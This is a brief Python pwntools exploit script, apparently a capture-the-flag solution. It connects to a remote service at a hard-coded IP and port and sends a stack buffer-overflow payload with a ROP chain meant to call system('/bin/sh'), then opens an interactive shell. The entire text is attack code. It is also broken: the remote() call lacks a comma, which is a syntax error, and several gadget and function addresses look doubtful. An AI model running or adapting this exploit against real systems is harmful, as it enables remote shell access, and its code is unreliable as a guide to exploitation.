from pwn import *
#p = process('./pwn')
p = remote('114.67.175.224' 10444)

p.recvuntil('Please Input your name')

pop_rdi_ret = 0x404018
system_addr = 0x403FD8
binsh_addr =0x402004

payload = b'a' * 32 + p64(1) + p64(pop_rdi_ret) + p64(binsh_addr) + p64(system_addr)
p.send(payload)
p.interactive()